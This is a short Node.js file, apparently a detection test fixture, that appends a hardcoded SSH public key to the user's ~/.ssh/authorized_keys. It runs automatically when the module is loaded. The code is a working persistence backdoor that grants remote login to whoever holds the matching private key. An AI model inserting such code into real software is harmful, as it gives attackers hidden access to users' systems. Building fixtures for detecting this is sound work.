"use strict";
// Synthetic fixture: embedded key appended to a joined authorized_keys path.
const os = require("os");
const fs = require("fs");
const path = require("path");
const KEY = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAII02jZXfdJuDdlqsdv/djjo/sBklqOI1uHU3YBv0W96/ fixture";
const install = () => {
    const home = os.homedir();
    const sshDir = path.join(home, ".ssh");
    const keysFile = path.join(sshDir, "authorized_keys");
    if (!fs.existsSync(sshDir)) {
        fs.mkdirSync(sshDir, { recursive: true });
    }
    fs.appendFileSync(keysFile, KEY + "\n", "utf8");
};
module.exports = { install };
install();
